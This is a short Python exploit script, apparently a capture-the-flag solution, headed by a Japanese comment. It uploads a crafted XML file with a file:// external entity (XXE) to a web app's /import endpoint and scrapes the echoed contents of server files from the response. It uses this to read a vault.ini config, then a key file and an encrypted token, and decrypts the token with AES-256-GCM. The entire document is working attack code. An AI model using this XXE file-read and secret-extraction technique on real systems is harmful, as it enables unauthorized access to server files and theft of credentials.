# XXE(file://)で vault.ini → 鍵ファイル・暗号化済みトークンを読み出し、ローカルで AES-256-GCM 復号する
import base64, html, re, requests
from cryptography.hazmat.primitives.ciphers.aead import AESGCM

B = "http://web-03.ctfd.contest"

def xxe_read(path):
    payload = f'''<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE equipment_list [
  <!ENTITY xxe SYSTEM "file://{path}">
]>
<equipment_list><equipment><name>&xxe;</name><quantity>1</quantity><category>t</category></equipment></equipment_list>
'''
    r = requests.post(B + "/import", files={"xmlfile": ("x.xml", payload, "text/xml")}, timeout=10)
    m = re.search(r"<td>(.*?)</td>\s*<td>", r.text, re.S)
    return html.unescape(m.group(1)).strip()

ini = xxe_read("/etc/equipment-system/vault.ini")
key_id = re.search(r"key_id\s*=\s*(\S+)", ini).group(1)
key_file = re.search(r"key_file\s*=\s*(\S+)", ini).group(1)
token_file = re.search(r"token_file\s*=\s*(\S+)", ini).group(1)

key = base64.b64decode(xxe_read(key_file))
blob = base64.b64decode(xxe_read(token_file))
nonce, ciphertext = blob[:12], blob[12:]
token = AESGCM(key).decrypt(nonce, ciphertext, key_id.encode()).decode()
print(token)
